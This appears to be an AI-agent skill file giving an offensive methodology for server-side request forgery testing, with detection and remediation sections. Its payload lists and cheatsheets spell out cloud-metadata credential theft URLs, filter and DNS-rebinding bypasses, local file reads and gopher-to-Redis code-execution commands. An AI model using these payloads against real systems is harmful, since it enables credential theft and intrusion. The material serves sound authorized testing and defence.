---
name: godmode-ssrf
description: "Server-side request forgery for authorized web and API testing: detect and exploit full-read, blind, and semi-blind SSRF to reach internal services and cloud metadata. Covers cloud IMDS looting (AWS IMDSv1 and IMDSv2 token dance, GCP, Azure, DigitalOcean, Alibaba), allowlist/denylist bypass (IP encoding, decimal/octal/IPv6, DNS rebinding, redirect chains, URL-parser confusion), alternative schemes (gopher, file, dict, ftp, ldap), blind SSRF via OAST, and SSRF→RCE pivots (Redis/gopher, internal admin panels, unauth internal APIs). Load when any user-controllable value becomes a server-side request — URLs, webhooks, PDF/SVG/image fetchers, file imports, link previews, XML/SAML parsers, or API callbacks."
version: "1.1.0"
last_verified: "2026-12-25"
category: web
surface: "Web application / API / Cloud workload"
severity: critical
difficulty: intermediate
triggers:
  - "ssrf"
  - "server-side request forgery"
  - "blind ssrf"
  - "cloud metadata"
  - "imds"
  - "169.254.169.254"
  - "dns rebinding"
  - "gopher ssrf"
  - "webhook ssrf"
  - "url fetch vulnerability"
tags:
  - ssrf
  - web
  - cloud
  - owasp-top-10
mitre:
  - T1190
  - T1552.005
  - T1535
cwe:
  - CWE-918
  - CWE-611
owasp:
  - "A10:2021"
  - "API7:2023"
  - "WSTG-INPV-19"
capec:
  - CAPEC-664
tools:
  - burp-suite
  - interactsh
  - ssrfmap
  - gopherus
  - collaborator
  - dnsrebind
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-xxe
  - godmode-rce
  - godmode-sqli
  - godmode-waf-bypass
authorization: required
sources:
  - title: "PortSwigger Web Security Academy — Server-side request forgery (SSRF)"
    url: "https://portswigger.net/web-security/ssrf"
    kind: docs
  - title: "PortSwigger Web Security Academy — Blind SSRF"
    url: "https://portswigger.net/web-security/ssrf/blind"
    kind: docs
  - title: "OWASP WSTG — Testing for Server-Side Request Forgery (WSTG-INPV-19)"
    url: "https://owasp.org/www-project-web-security-testing-guide/stable/4-Web_Application_Security_Testing/07-Input_Validation_Testing/19-Testing_for_Server-Side_Request_Forgery"
    kind: standard
  - title: "PayloadsAllTheThings — Server Side Request Forgery"
    url: "https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Server%20Side%20Request%20Forgery/README.md"
    kind: research
  - title: "AWS — Use IMDSv2 (session-oriented requests)"
    url: "https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/configuring-instance-metadata-service.html"
    kind: docs
  - title: "Assetnote — Blind SSRF chains"
    url: "https://blog.assetnote.io/2021/01/13/blind-ssrf-chains/"
    date: "2021-01"
    kind: research
  - title: "Gopherus — gopher payload generator for SSRF→RCE"
    url: "https://github.com/tarunkant/Gopherus"
    kind: tool
  - title: "NVD — CVE-2024-29415 (node 'ip' SSRF via non-standard IP representations)"
    url: "https://nvd.nist.gov/vuln/detail/CVE-2024-29415"
    date: "2024-05"
    kind: cve
  - title: "GHSA-gp2f-7wcm-5fhx — Craft CMS SSRF filter bypass via DNS rebinding"
    url: "https://osv.dev/vulnerability/GHSA-gp2f-7wcm-5fhx"
    date: "2026-02"
    kind: advisory
  - title: "F5 Labs / CSO — SSRF campaigns targeting AWS EC2 metadata credentials"
    url: "https://www.csoonline.com/article/3959148/hackers-attempted-to-steal-aws-credentials-using-ssrf-flaws-within-hosted-sites.html"
    date: "2025-03"
    kind: blog
  - title: "Truffle Security — Bypassing SSRF protections to reach cloud metadata (3 IMDSv2 bypass techniques)"
    url: "https://trufflesecurity.com/research/vulnerability-research/bypassing-ssrf-protections-cloud-metadata"
    date: "2025"
    kind: research
  - title: "Intigriti — Exploiting PDF generators: finding SSRF in PDF generators"
    url: "https://intigriti.com/researchers/blog/hacking-tools/exploiting-pdf-generators-a-complete-guide-to-finding-ssrf-vulnerabilities-in-pdf-generators"
    kind: research
  - title: "VulnCheck — Monsta FTP SSRF IPv6 blocklist bypass"
    url: "https://www.vulncheck.com/blog/monsta-ftp-ssrf-ipv6-blocklist-bypass"
    kind: research
  - title: "Miggo / NVD — CVE-2026-27127 (Craft CMS DNS-rebinding bypass of CVE-2025-68437 SSRF fix)"
    url: "https://www.miggo.io/vulnerability-database/cve/CVE-2026-27127"
    date: "2026-02"
    kind: cve
  - title: "DEF CON 27 — Ben Sadeghipour & Cody Brocious: Owning the Clout through SSRF and PDF generators"
    url: "https://www.slideshare.net/slideshow/def-con-27-ben-sadeghipour-owning-the-clout-through-ssrf-and-pdf-generators/231811007"
    date: "2019-08"
    kind: talk
  - title: "HackTricks — SSRF (Server Side Request Forgery)"
    url: "https://book.hacktricks.xyz/pentesting-web/ssrf-server-side-request-forgery"
    kind: research
---

# Server-Side Request Forgery — Offensive Testing Methodology

SSRF turns the server into your proxy: you make *it* send HTTP(S) (or gopher/file/dict/…) requests to destinations it trusts and you don't normally reach — internal services, the cloud metadata endpoint, link-local addresses, admin panels on localhost. In cloud estates the crown jewel is the **instance metadata service (IMDS)**, where a successful fetch yields temporary IAM credentials. Full-read SSRF is easy; the real engagement work is **blind** SSRF, **allowlist bypass**, and turning read into **RCE**.

> **Authorization:** Only drive server-side requests to destinations within scope. Hitting live internal services (databases, admin panels, cloud metadata on a production workload) can mutate state or expose credentials — prefer read-only probes, use OAST for blind confirmation, and get explicit approval before exfiltrating cloud credentials or pivoting to RCE. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Find request-making features:** URL inputs, webhooks, "fetch from URL" imports, PDF/HTML-to-image renderers, SVG/XML parsers, link unfurlers, SSO/OIDC discovery URLs, image proxies, SSRF-via-XXE.
2. **Classify the channel:** full response returned (easy), partial/error-only (semi-blind), or no response at all (blind → OAST).
3. **Prove outbound control** to your collaborator; then pivot inward (`127.0.0.1`, `localhost`, internal ranges, cloud metadata IP).
4. **Defeat filters** (encoding, DNS rebinding, redirects, scheme tricks) when direct internal hits are blocked.
5. **Escalate:** loot cloud IMDS creds, reach internal admin/unauth APIs, or chain gopher→Redis/other for RCE.
6. **Prove impact safely** and report with network-layer remediation.

---

## Reconnaissance & Surface Mapping

```text
# Obvious sinks
?url=  ?uri=  ?path=  ?dest=  ?redirect=  ?next=  ?feed=  ?host=  ?to=  ?img=  ?callback=
POST {"webhook":"https://..."}  {"avatar_url":"..."}  {"import_from":"..."}
# Non-obvious sinks (high value, often unvalidated)
PDF/screenshot generators (wkhtmltopdf/headless Chrome), image/SVG processors (ImageMagick),
XML/SAML/SOAP parsers (XXE->SSRF), OIDC/SAML metadata & JWKS URLs, RSS/Atom importers,
"test connection" buttons (DB/SMTP/LDAP host fields), proxy/CORS-anywhere endpoints.
```

Set the host/path to your collaborator and watch for the callback — it tells you the exact client (library, version in `User-Agent`), whether redirects are followed, and whether DNS is resolved server-side.

---

## Detection & Triage

### Prove outbound, then pivot

```text
# 1. outbound control (works even when the response is not shown)
url=https://<id>.oast.site/            -> DNS + HTTP hit = SSRF confirmed
# 2. loopback / internal
url=http://127.0.0.1/                   url=http://localhost/
url=http://127.0.0.1:6379/             (port-scan internal services by timing/response diff)
url=http://169.254.169.254/            (cloud metadata — see below)
```

Decision tree:

- **Full response returned** → full-read SSRF. Enumerate internal hosts/ports via response differences; read metadata directly.
- **Different status/latency for open vs closed internal ports** → semi-blind internal **port scanner**; map the internal network.
- **No response, but OAST callback fires** → **blind** SSRF. Use it for internal port scan (callback vs no callback) and metadata exfil via gopher/redirect where possible.
- **No callback at all** → likely not SSRF, or egress fully filtered; try alternative schemes and DNS rebinding before giving up.

---

## Exploitation

### Cloud metadata (the highest-value target)

```text
# AWS IMDSv1 (no token — if reachable, instant creds)
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/latest/meta-data/iam/security-credentials/        # list role name
http://169.254.169.254/latest/meta-data/iam/security-credentials/<ROLE>  # AccessKeyId/SecretAccessKey/Token
http://169.254.169.254/latest/user-data                                  # often secrets/bootstrap

# AWS IMDSv2 (token required). You need an SSRF that can send a PUT with a custom header,
# OR a second request reusing the token. Full-read SSRF that controls method+headers:
PUT http://169.254.169.254/latest/api/token   Header: X-aws-ec2-metadata-token-ttl-seconds: 21600
# then GET with  X-aws-ec2-metadata-token: <token>
# IMDSv2 defeats most GET-only SSRF — note that as the control that saved them.

# GCP (requires the Metadata-Flavor header → needs header control or gopher)
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
  Header: Metadata-Flavor: Google
# Azure (requires Metadata: true header)
http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/
  Header: Metadata: true
# DigitalOcean / Alibaba / Oracle have analogous 169.254.169.254 paths
http://169.254.169.254/metadata/v1/            # DigitalOcean
http://100.100.100.100/latest/meta-data/       # Alibaba Cloud
```

If the service enforces **IMDSv2** and your SSRF can't set headers / do the PUT token dance, metadata is effectively protected — document that as the mitigating control. Where you *can* control headers (or use gopher to craft a raw request), IMDSv2 falls.

### Allowlist / denylist bypass

When `127.0.0.1`/`169.254.169.254`/internal ranges are blocked, defeat the parser or the resolver:

```text
# Alternative IP encodings of 127.0.0.1 / 169.254.169.254
http://127.1/                 http://0/                  http://0.0.0.0/
http://2130706433/            (decimal)                  http://0x7f000001/   (hex)
http://0177.0.0.1/            (octal)                    http://127.0.0.1.nip.io/
http://[::1]/   http://[::ffff:127.0.0.1]/   http://[0:0:0:0:0:ffff:7f00:1]/   (IPv6)
http://169.254.169.254 -> http://0251.0376.0251.0376/   (octal)  http://2852039166/ (decimal)
# Non-standard reps that fooled CWE-918 libraries (e.g. node 'ip' CVE-2024-29415)
# "Fake" host that resolves to internal, or credential/host confusion:
http://expected-host.com@169.254.169.254/        http://169.254.169.254#expected-host.com/
http://169.254.169.254%2f%2e%2e/                 (path/parser confusion)
# Attacker-controlled DNS that resolves to an internal IP
http://metadata.attacker.com/   (A record -> 169.254.169.254)
```

### DNS rebinding (TOCTOU between validation and fetch)

The classic modern bypass: the app resolves the hostname to validate it (gets a public IP, passes), then resolves **again** when fetching (your DNS server now answers with `169.254.169.254`). Any app that doesn't pin the validated IP is vulnerable — this is exactly the Craft CMS `GHSA-gp2f-7wcm-5fhx` class.

```text
# Use a rebinding service or your own authoritative DNS with a 0-TTL record
http://<pub-ip>.<internal-ip>.rbndr.us/      # rebinds between two A records
http://7f000001.c0a80001.rbndr.us/           # 127.0.0.1 <-> 192.168.0.1
# Confirm: same hostname validated OK, then the fetch lands internally.
```

### Redirect-based bypass

If the fetcher **follows redirects**, host a redirector that validates clean but 302s to the internal target:

```text
# your endpoint responds: 302 Location: http://169.254.169.254/latest/meta-data/
url=https://your-redirector.test/go
# 30x to gopher:// sometimes survives naive http(s)-only allowlists
```

### Alternative schemes → beyond HTTP

```text
file:///etc/passwd                 file:///proc/self/environ      # local file read (if scheme allowed)
dict://127.0.0.1:6379/info                                        # banner-grab / simple interaction
ftp://127.0.0.1/                   ldap://127.0.0.1/
gopher://127.0.0.1:6379/_<raw redis protocol>                     # arbitrary TCP bytes -> RCE pivots
```

`gopher://` is the SSRF→RCE workhorse: it lets you send arbitrary bytes to a TCP port, so you can speak Redis/FastCGI/SMTP/memcached/etc. directly.

### SSRF → RCE pivots

```bash
# Generate a gopher payload for an internal Redis (write a cron job / SSH key / module)
python3 gopherus.py --exploit redis
# -> gopher://127.0.0.1:6379/_<url-encoded RESP commands>  (paste into the SSRF url param)
# Automated internal exploitation
python3 ssrfmap.py -r request.txt -p url -m redis,readfiles,portscan
```

Common chains: gopher→**Redis** (write webshell to web root, inject SSH key, or load a malicious module); SSRF→internal **admin panel** with no auth from localhost; SSRF→internal **unauth API** (metrics/actuator/debug endpoints, e.g. Spring Boot `/actuator/env` leaking secrets); SSRF→**XXE** or vice-versa. Gate RCE steps behind explicit approval.

---

## Payload Arsenal

High-signal selection below. The **exhaustive set** — the full AWS/GCP/Azure/OCI/DO/Alibaba/Kubernetes metadata dances, every IP-encoding and parser-confusion variant, all schemes (gopher/dict/file/ftp/ldap/tftp), DNS-rebinding recipes, PDF/headless-Chrome/SVG sink payloads, and gopher protocol strings for Redis/FastCGI/SMTP/memcached/MySQL — is in [`arsenal.md`](arsenal.md). Classify the channel (full-read / semi-blind / blind) and confirm the client's behaviour (from the OAST `User-Agent`) before choosing.

```text
# 1. CONFIRM outbound control (works even when the response is hidden)
http://<id>.oast.site/            http://<id>.oast.site:80/       # DNS + HTTP = SSRF

# 2. INTERNAL pivot
http://127.0.0.1/   http://localhost/   http://[::1]/   http://127.0.0.1:6379/

# 3. AWS metadata — IMDSv1 (instant creds if reachable)
http://169.254.169.254/latest/meta-data/iam/security-credentials/
http://169.254.169.254/latest/meta-data/iam/security-credentials/<ROLE>
http://169.254.169.254/latest/user-data
# AWS IMDSv2 token dance (needs method + header control, or gopher)
PUT http://169.254.169.254/latest/api/token   -H 'X-aws-ec2-metadata-token-ttl-seconds: 21600'
GET http://169.254.169.254/latest/meta-data/… -H 'X-aws-ec2-metadata-token: <token>'

# 3b. GCP (header required) / Azure (header required)
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
  -H 'Metadata-Flavor: Google'
http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/
  -H 'Metadata: true'
# other clouds
http://169.254.169.254/metadata/v1/            # DigitalOcean
http://100.100.100.100/latest/meta-data/       # Alibaba

# 4. FILTER BYPASS (encodings of 127.0.0.1 / 169.254.169.254)
http://127.1/   http://0/   http://2130706433/   http://0x7f000001/   http://0177.0.0.1/
http://127.0.0.1.nip.io/   http://[::ffff:169.254.169.254]/   http://a@169.254.169.254/
http://169.254.169.254#@expected-host.com/      http://2852039166/   (169.254.169.254 decimal)

# 5. SCHEMES → beyond HTTP
file:///etc/passwd      dict://127.0.0.1:6379/info      gopher://127.0.0.1:6379/_<RESP bytes>
```

---

## Current Techniques & Recent CVEs

Keep dated and sourced; verify versions against vendor advisories before reporting.

| Date | Technique / CVE | Applies to | Notes / Source |
|---|---|---|---|
| 2024-05 | **CVE-2024-29415 — non-standard IP representation bypass** | apps using node `ip` package `isPublic()`/`isPrivate()` | Octal/decimal/mixed reps misclassified as public → SSRF filter bypass — NVD |
| 2024-01 | **CVE-2024-0455 — SSRF → EC2 credential theft** | AnythingLLM web scraper | Reaches `169.254.169.254`; fix drops traffic to IMDS via iptables — vendor |
| 2025-09 | **CVE-2025-51591 — SSRF via iframe to IMDS/private resources** | Pandoc (HTML→ conversion) | Document converter fetches attacker URLs incl. metadata — vendor advisory |
| 2026-02 | **GHSA-gp2f-7wcm-5fhx / CVE-2026-27127 — DNS rebinding bypass of SSRF fix** | Craft CMS (bypass of the CVE-2025-68437 fix; CVSS ~7.0) | Validation and fetch do separate DNS lookups; the fix only covered IPv6 — rebinding reaches all blocked IPs; pin the IP — OSV / Miggo |
| 2025 | **Spray&Pray4Bind — DNS rebinding against modern caching defenses** (Azure CVE-2025-29972) | Azure Storage Resource Provider SSRF (CVSS 9.9); technique generalizes | Novel rebinding that defeats resolver caching to win the validate→fetch race; chained SSRFs for tenant compromise — con talk |
| 2025 | **3 IMDSv2 bypass techniques against common web frameworks** | Apps where IMDSv2 is *improperly configured* (hop limit, proxying) | Reach EC2 metadata despite IMDSv2 when the token/header path is mishandled — Truffle Security |
| 2025 | **Monsta FTP — IPv6-mapped blocklist bypass** | SSRF denylists that only model IPv4 | IPv4-mapped IPv6 (`::ffff:169.254.169.254`) slips the blocklist; fix added a post-connect recheck — VulnCheck |
| 2025-09 | **CVE-2025-51591 — SSRF via iframe to IMDS/private resources** | Pandoc (HTML→ conversion) | Document converter fetches attacker URLs incl. metadata — vendor advisory |
| 2026 | **Budibase (CVE-2026-54353) — DNS-pinning fix silently bypassed on the REST path** | Budibase REST datasource | Pinning defeated on the most-used outbound path; rebinding still reaches metadata — advisory |
| ongoing | **PDF / headless-Chrome / SVG renderers as SSRF sinks** | wkhtmltopdf, HeadlessChrome, Gotenberg (GHSA-chwh-f6gm-r836 redirect deny-list bypass), ImageMagick/SVG | User HTML/SVG rendered server-side fetches internal/loopback; redirect-based deny-list bypass — Intigriti / DEF CON 27 / advisories |
| 2025-03 | **In-the-wild IMDS credential harvesting via app SSRF** | AWS EC2 workloads on IMDSv1 | Multi-day campaign hitting `169.254.169.254` through site SSRF — F5 Labs / CSO |
| ongoing | **Blind SSRF → RCE via gopher/Redis** | internal Redis/FastCGI reachable from the app | Gopherus/SSRFmap craft raw protocol bytes — Assetnote / tool docs |

Prefer citing the vendor advisory for any CVE-specific claim; do not invent CVE numbers. CVE mappings for the Craft CMS rebinding bypass differ across trackers (GHSA-gp2f-7wcm-5fhx vs CVE-2026-27127) — confirm against NVD before reporting.

---

## Bypass Playbook

Each bypass is tied to the defense it defeats. The **full playbook** — every IP-encoding table, parser-confusion matrix, DNS-rebinding recipes (incl. caching-defeating variants), redirect chains, scheme tricks, and IPv6/mapped-address bypasses — is in [`bypasses.md`](bypasses.md). Match each to the observed client/library (from the OAST `User-Agent`) rather than spraying. Cross-surface WAF evasion lives in `godmode-waf-bypass`.

| Defense in place | Bypass class |
|---|---|
| Denylist of `127.*`/`169.254.*`/RFC1918 (string match) | alt IP encodings (decimal/octal/hex/IPv6), short forms (`127.1`, `0`), `nip.io`/`sslip.io` |
| Denylist that only models IPv4 | IPv4-mapped IPv6 `[::ffff:169.254.169.254]`, `[::1]`, IPv6 shorthand (Monsta FTP class) |
| URL-parser validates host, client dials differently | credential-in-URL `a@169.254.169.254`, `#`/`\`/`%2f` confusion, parser desync |
| Resolve-then-validate (no IP pin) | **DNS rebinding** (0-TTL / rotating A records); caching-defeat variants (Spray&Pray4Bind) |
| http(s)-only allowlist, follows redirects | redirector returns `302 Location: http://169.254.169.254/…` or `gopher://` |
| GET-only SSRF vs **IMDSv2** | header/method control, gopher raw request, or misconfigured hop-limit/proxy (Truffle 2025) |
| Scheme blocklist | case variation (`GopHer://`), redirect downgrade to `gopher:`/`file:` |
| Allowlist of a trusted domain | open-redirect on the allowlisted host → chains to internal |

---

## Proving Impact (Safe PoC)

- **Blind:** a single DNS/HTTP callback to your collaborator with a unique subdomain proves server-side request control — enough for a finding.
- **Internal reach:** fetch a benign internal page (e.g. an internal health-check or a 401 from an internal admin panel) and screenshot the differential — proves the pivot without touching data.
- **Cloud metadata:** retrieve a **non-sensitive** metadata field first (`instance-id`, `ami-id`). Only pull IAM credentials with explicit approval, and if you do, **redact** the secret in the report and note that the role name + confirmed reachability already proves criticality. Never use looted creds to act in the account unless the ROE authorizes it.
- **Gopher/RCE:** demonstrate with a benign command (write a timestamped canary file, `id` to a log) rather than a destructive payload.

---

## Detection / Defender View

- **In logs:** outbound requests from app servers to `169.254.169.254`/`metadata.google.internal`/link-local/RFC1918 addresses; requests to `*.oast.site`/`*.rbndr.us`/`nip.io`; URL params containing IPs, `@`, `gopher:`, `file:`, decimal/hex hosts; many sequential internal ports (SSRF port scan).
- **Signatures/queries:** CRS SSRF rules; egress proxy logs showing app→metadata hits; **IMDS access logs** — any IMDSv1 call or a PUT to `/latest/api/token` from an unexpected process; VPC flow logs to 169.254.169.254.
- **Hunt:** app workload resolving a hostname twice with differing answers (DNS rebinding); spikes of 30x-followed fetches; GuardDuty `UnauthorizedAccess:IAMUser/InstanceCredentialExfiltration` (IMDS creds used from outside the instance).

## Remediation

- **Enforce IMDSv2 and set the hop limit to 1** (and disable IMDSv1) so GET-only SSRF cannot read credentials and the token can't traverse a proxy/container boundary.
- **Default-deny egress:** block app workloads from reaching `169.254.169.254`/link-local and arbitrary internal ranges at the network/metadata-proxy layer.
- **Validate then pin:** resolve the hostname once, validate the *resolved IP* against a denylist (loopback, link-local, RFC1918, metadata), and **connect to that exact IP** — kills DNS rebinding. Re-validate after every redirect, or disable redirect following.
- **Allowlist destinations** (schemes = http/https only; host = explicit allowlist) rather than denylisting; reject `gopher/file/dict/ftp/ldap`.
- **Least-privilege IAM** on the instance role so even looted creds are low-impact; short credential TTLs.
- Treat SSRF-adjacent parsers (XML/SVG/PDF) as request-makers and apply the same controls (`godmode-xxe`).

## Engagement Cheatsheet

```bash
# 1. confirm outbound
url=https://<id>.oast.site/        -> callback = SSRF
# 2. pivot internal + metadata
url=http://127.0.0.1/   url=http://169.254.169.254/latest/meta-data/iam/security-credentials/
# 3. bypass filters
http://2130706433/   http://127.0.0.1.nip.io/   http://a@169.254.169.254/   DNS-rebind rbndr.us
# 4. escalate
python3 gopherus.py --exploit redis     python3 ssrfmap.py -r req.txt -p url -m redis,portscan
# 5. prove safely (benign metadata field / canary), report with IMDSv2 + egress remediation
```

## Pitfalls & OPSEC

- **IMDSv2** silently defeats GET-only SSRF — don't report "metadata unreachable" without trying the PUT-token path / header control / gopher.
- Many fetchers **don't follow redirects** or strip non-http schemes — confirm client behavior from the OAST `User-Agent` before relying on 30x/gopher.
- DNS rebinding needs a **short/zero TTL** and sometimes multiple attempts to win the race; some resolvers cache or pin — retry and vary.
- Internal port scans via timing are noisy and slow; keep them tight and in-scope.
- Looting real IAM credentials is high-impact and may be out of safe scope — confirm authorization, redact, and never pivot into the account without ROE sign-off.
- SSRF through PDF/image/XML processors may run as a different (often more privileged) service account — note the execution context.

## Key References

- CWE-918 (SSRF), CWE-611 (XXE→SSRF); OWASP A10:2021, API7:2023; WSTG-INPV-19; CAPEC-664; ATT&CK T1190, T1552.005, T1535.
- PortSwigger Web Security Academy — SSRF and Blind SSRF — https://portswigger.net/web-security/ssrf
- OWASP WSTG — Testing for SSRF — https://owasp.org
- PayloadsAllTheThings — Server Side Request Forgery — https://github.com/swisskyrepo/PayloadsAllTheThings
- AWS — IMDSv2 docs — https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/configuring-instance-metadata-service.html
- Assetnote — Blind SSRF chains — https://blog.assetnote.io/2021/01/13/blind-ssrf-chains/
- Gopherus / SSRFmap — gopher & automated SSRF exploitation — https://github.com/tarunkant/Gopherus
- Truffle Security — Bypassing SSRF protections to reach cloud metadata (3 IMDSv2 bypasses, 2025)
- Intigriti — Exploiting PDF generators (SSRF); DEF CON 27 — Owning the Clout through SSRF & PDF generators
- VulnCheck — Monsta FTP SSRF IPv6 blocklist bypass
- CVEs — CVE-2024-29415, CVE-2024-0455, CVE-2025-51591, CVE-2025-29972 (Azure), CVE-2026-27127 / GHSA-gp2f-7wcm-5fhx (Craft CMS), CVE-2026-54353 (Budibase) — see NVD/OSV
- Companion files in this skill folder: `arsenal.md` (full metadata dances + schemes + gopher strings), `bypasses.md` (full filter/rebinding/redirect bypasses)
- HackTricks — SSRF — https://book.hacktricks.xyz/pentesting-web/ssrf-server-side-request-forgery
